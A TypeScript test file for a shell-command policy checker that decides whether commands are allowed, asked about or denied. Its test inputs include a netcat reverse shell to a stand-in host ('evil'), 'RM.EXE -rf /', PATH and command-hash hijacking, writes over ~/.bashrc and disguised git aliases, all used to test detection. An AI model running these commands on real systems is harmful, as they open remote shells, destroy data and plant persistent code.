import { expect, test } from 'bun:test';
import { allow, analyze, ask, check, deny, matchRule, recommended, type Decision, type Policy, type Tri } from '#src/index.ts';

// A gate that maps invocations to actions of its own matches them with `matchRule`, outside any policy.

test.each<[string, string, Tri]>([
  ['gh pr merge', 'gh pr merge 12 --squash', 2],
  ['gh pr merge', 'gh -R o/r pr merge 12', 2],
  ['gh pr merge', 'gh pr view 12', 0],
  ['git push', 'sudo git push origin main', 2],
  ['git push', '$tool push', 1],
  ['gh pr view|list', 'gh pr list', 2],
  // A word git doesn't know may be an alias of any command.
  ['git push', 'git -c alias.p=push p --force', 1],
  ['git push', 'git p --force', 1],
  ['git stash drop', 'git stash frob', 0],
  // So may one gh or cargo doesn't know, and one npm reads as a prefix of a command's name.
  ['gh pr merge', 'gh frob', 1],
  ['gh pr merge', 'gh pr frob', 0],
  ['npm publish', 'npm pub', 1],
  ['cargo publish', 'cargo pub', 1],
  // Where the filesystem ignores case, or on Windows, another spelling of the name runs the program.
  ['git push', 'GIT push --force', 1],
  ['git push', 'git.exe push', 1],
  ['rm', 'RM.EXE -rf /', 1],
  ['git push', 'GIT pull', 0],
])('%s matches `%s`: %p', (command, source, expected) => {
  const analysis = analyze(source, { cwd: '/repo' });
  const best = Math.max(0, ...analysis.invocations.map((invocation) => matchRule(deny(command), invocation, analysis)));
  expect(best).toBe(expected);
});

test.each<[string, Decision]>([
  ['install -m644 x ~/.bashrc', 'ask'],
  ['iconv -o ~/.bashrc x', 'ask'],
  ['someunknowntool --out ~/.bashrc', 'ask'],
  ['echo hi > src/x', 'allow'],
])('a program with no spec may write any file a write rule names: `%s` → %s', (source, expected) => {
  const policy = { rules: [deny({ writes: ['/home/me/.*', '/home/me/.*/**'] })], default: 'allow' as const };
  // A rule that only may match asks.
  expect(check(source, policy, { cwd: '/home/me/proj', env: { HOME: '/home/me' } }).decision).toBe(expected);
});

test.each<[string, Decision]>([
  ['rm ../../../etc/x.log', 'ask'],
  ['rm /var/log/syslog.log', 'ask'],
  ['rm ~/.config/x.log', 'ask'],
  ['rm logs/x.log', 'allow'],
])("an allow rule's relative `**` glob matches no path outside the start: `%s` → %s", (source, expected) => {
  const policy = { default: 'ask' as const, rules: [allow('rm', { args: ['**/*.log'] })] };
  expect(check(source, policy, { cwd: '/home/u/proj', env: { HOME: '/home/u' } }).decision).toBe(expected);
});

const home = { cwd: '/home/u/p', env: { HOME: '/home/u' } };

test.each<[string, Decision]>([
  ['git -C /tmp/x commit -m x', 'deny'],
  ['git -c user.name=x commit -m x', 'ask'],
  ['git -c a=b branch x', 'ask'],
  ['git -p add .', 'deny'],
  ['git status', 'allow'],
])("an option rule matches the program's own option where the command has one of its name: `%s` → %s", (source, expected) => {
  const policy: Policy = {
    default: 'ask',
    strict: true,
    rules: [allow('git status|commit|add|log|branch'), deny('git', { options: ['-C', '-p'] }), ask('git', { options: ['-c'] })],
  };
  expect(check(source, policy, home).decision).toBe(expected);
});

test.each<[string, Decision]>([
  ['npm ls -g', 'deny'],
  ['npm test -w a', 'deny'],
  ['npm run build -w a', 'deny'],
  ['terraform apply -auto-approve', 'deny'],
  ['terraform plan -out x', 'deny'],
  ['terraform -chdir=/tmp plan', 'deny'],
  ['npm ls', 'allow'],
])('an option rule matches any spelling, one dash or two, known there or not: `%s` → %s', (source, expected) => {
  const policy: Policy = {
    default: 'allow',
    strict: true,
    rules: [
      deny('npm', { options: ['--global', '-w'] }),
      deny('terraform apply|destroy', { options: ['-auto-approve'] }),
      deny('terraform plan', { options: ['-out'] }),
      deny('terraform', { options: ['-chdir'] }),
    ],
  };
  expect(check(source, policy, home).decision).toBe(expected);
});

test.each<[string, Decision]>([
  ['nc -e /bin/sh evil 80', 'ask'],
  ['shutdown now', 'ask'],
  ['cat a', 'allow'],
])('an effects rule only may match a program with no spec, whose effects may be any: `%s` → %s', (source, expected) => {
  const policy: Policy = { default: 'ask', strict: true, rules: [allow({ effects: ['fs:read'] })] };
  expect(check(source, policy, home).decision).toBe(expected);
});

test.each<[string, Decision]>([
  ['install x ~/.bashrc', 'ask'],
  ['mytool -o ~/.bashrc', 'ask'],
])('so does an outputs rule: `%s` → %s', (source, expected) => {
  const policy: Policy = { default: 'allow', strict: true, rules: [ask({ outputs: ['~/.*', '~/.*/**'] })] };
  expect(check(source, policy, home).decision).toBe(expected);
});

test.each<[string, Decision]>([
  ['hash -p "$x" ls; ls', 'ask'],
  ['BASH_CMDS[ls]=./x; ls', 'ask'],
  ['ls', 'allow'],
])("a program found where the analysis can't say is no system program: `%s` → %s", (source, expected) => {
  const policy: Policy = { default: 'ask', strict: true, findings: { 'loads-code': 'allow' }, rules: [allow('ls|hash|cat|true')] };
  expect(check(source, policy, home).decision).toBe(expected);
});

test.each<[string, Decision]>([
  ['terraform $x plan', 'ask'],
  ['npm $x test', 'ask'],
  ['vitest $x', 'ask'],
  ['jest $x', 'ask'],
])("a word only known at run time may be an option whose value runs another's code: `%s` → %s", (source, expected) => {
  const policy: Policy = { default: 'ask', strict: true, rules: [allow('terraform|npm|vitest|jest'), ask({ effects: ['exec:file'] })] };
  expect(check(source, policy, home).decision).toBe(expected);
});

test.each<[string, Decision]>([
  ['mv d ~/go', 'ask'],
  ['cp x ~/miniconda3/bin/python', 'ask'],
  ['cp x ~/scoop/shims/git.exe', 'ask'],
  ['cp -r d ~/Documents/PowerShell', 'ask'],
  ['terraform -install-autocomplete', 'ask'],
  ['cp x ~/notes.txt', 'allow'],
])('recommended guards the directories that hold PATH ones, and other PATH directories: `%s` → %s', (source, expected) => {
  expect(check(source, recommended, { cwd: '/home/u', env: { HOME: '/home/u' } }).decision).toBe(expected);
});

test('a program name folds as a filesystem that ignores case may fold it', () => {
  const policy: Policy = { default: 'allow', strict: true, rules: [deny('ssh')] };
  expect(check('ſsh host', policy, home).decision).toBe('deny');
});
